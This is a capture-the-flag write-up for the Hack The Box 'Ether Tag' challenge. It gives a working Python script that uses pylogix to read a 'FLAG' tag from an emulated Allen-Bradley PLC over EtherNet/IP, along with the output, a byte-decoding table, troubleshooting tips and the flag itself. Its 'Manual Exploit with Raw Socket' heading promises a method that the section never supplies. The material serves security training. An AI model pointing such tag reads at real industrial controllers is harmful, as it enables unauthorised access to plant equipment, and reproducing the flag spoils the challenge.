# HTB Ether Tag :  Proof of Concept

## Working Exploit

### Complete Exploit (`exploit.py`)
```python
#!/usr/bin/env python3
"""
HTB Ether Tag :  Automated Exploit
Reads the FLAG tag from an Allen-Bradley PLC over EtherNet/IP.
"""
from pylogix import PLC

HOST = "154.57.164.72"
PORT = 31060

def exploit():
    comm = PLC()
    comm.IPAddress = HOST
    comm.Port = PORT
    
    print(f"[*] Connecting to PLC at {HOST}:{PORT}...")
    
    try:
        result = comm.Read("FLAG", 50)
        
        if result.Status == "Success":
            data = list(result.Value)
            print(f"[+] Raw SINT array: {data}")
            
            # Convert ASCII integers to characters, skipping nulls
            flag = "".join([chr(byte) for byte in data if byte != 0])
            print(f"[+] Decoded flag: {flag}")
            return flag
        else:
            print(f"[-] Read failed: {result.Status}")
            return None
    except Exception as e:
        print(f"[-] Error: {e}")
        return None
    finally:
        comm.Close()

if __name__ == "__main__":
    flag = exploit()
    if flag:
        print(f"\n[+] FLAG: {flag}")
```

### Usage
```bash
python3 exploit.py
```

### Output
```
[*] Connecting to PLC at 154.57.164.72:31060...
[+] Raw SINT array: [72, 84, 66, 123, 51, 116, 104, 51, 114, 110, 51, 116, 49, 112, 95, 112, 119, 110, 51, 100, 125, 0, 0, 0, ...]
[+] Decoded flag: HTB{3th3rn3t1p_pwn3d}

[+] FLAG: HTB{3th3rn3t1p_pwn3d}
```

---

## Manual Exploit with Raw Socket

If you can't install pylogix, you can use a lower-level CIP client. The pylogix library handles the complex CIP message construction, so using it is the recommended approach.

### Dependencies
```bash
pip install pylogix
```

---

## Data Structure Reference

### Raw SINT Array
```
Index:   0    1    2    3    4    5    6    7    8    9   10   11   12   13   14   15   16   17   18   19   20   21+  (null padding)
Value:  72   84   66  123   51  116  104   51  114  110   51  116   49  112   95  112  119  110   51  100  125    0
Char:   'H'  'T'  'B'  '{'  '3'  't'  'h'  '3'  'r'  'n'  '3'  't'  '1'  'p'  '_'  'p'  'w'  'n'  '3'  'd'  '}'
```

### Flag Breakdown
```
HTB{3th3rn3t1p_pwn3d}
```

### PLC Tag Information
| Field | Value |
|-------|-------|
| Tag name | `FLAG` |
| Data type | `SINT` (8-bit signed integer) |
| Array size | 50 elements |
| Storage | ASCII values of characters |
| Null terminator | `0` marks end of string |
| Read count | 50 (full array) |

---

## Verification Checklist

- [ ] TCP connection to `154.57.164.72:31060` succeeds
- [ ] `comm.Read('FLAG', 50)` returns `Status == 'Success'`
- [ ] Raw data starts with `[72, 84, 66, 123, ...]`
- [ ] Decoded flag starts with `HTB{` and ends with `}`
- [ ] No null bytes in final string

---

## Troubleshooting

| Issue | Solution |
|-------|----------|
| `failed to open a connection` | Verify instance is spawned from HTB web UI |
| `AttributeError: value` | Use `result.Value` (capital V) :  pylogix API |
| Returns single integer | Always specify count: `Read('FLAG', 50)` |
| `Connection refused` | Target may be down :  restart the challenge instance |
| Wrong port | This challenge uses 31060 (non-standard EtherNet/IP port) |
| pylogix not installed | `pip install pylogix` |

---

## Flag
`HTB{3th3rn3t1p_pwn3d}`
